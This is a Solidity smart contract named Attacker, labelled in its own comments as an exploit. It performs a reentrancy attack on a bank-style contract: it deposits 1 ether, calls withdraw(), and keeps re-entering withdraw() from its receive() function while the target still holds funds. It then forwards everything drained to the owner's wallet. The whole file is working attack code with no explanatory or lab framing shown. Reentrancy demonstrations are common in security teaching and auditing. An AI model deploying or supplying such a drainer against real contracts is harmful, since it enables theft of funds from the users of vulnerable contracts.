// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

/// @notice Exploit contract: re-enters withdraw() from receive().
contract Attacker {
    IBank public immutable bank;
    address public immutable owner;
    uint256 private constant STEP = 1 ether;

    constructor(address _bank) {
        bank = IBank(_bank);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.sender == owner, "not owner");
        require(msg.value == STEP, "send 1 ether");
        bank.deposit{value: STEP}();
        bank.withdraw(); // triggers receive() below

        // send everything we drained to the attacker's wallet
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {
        // keep re-entering while the bank still has at least STEP left
        if (address(bank).balance >= STEP) {
            bank.withdraw();
        }
    }
}
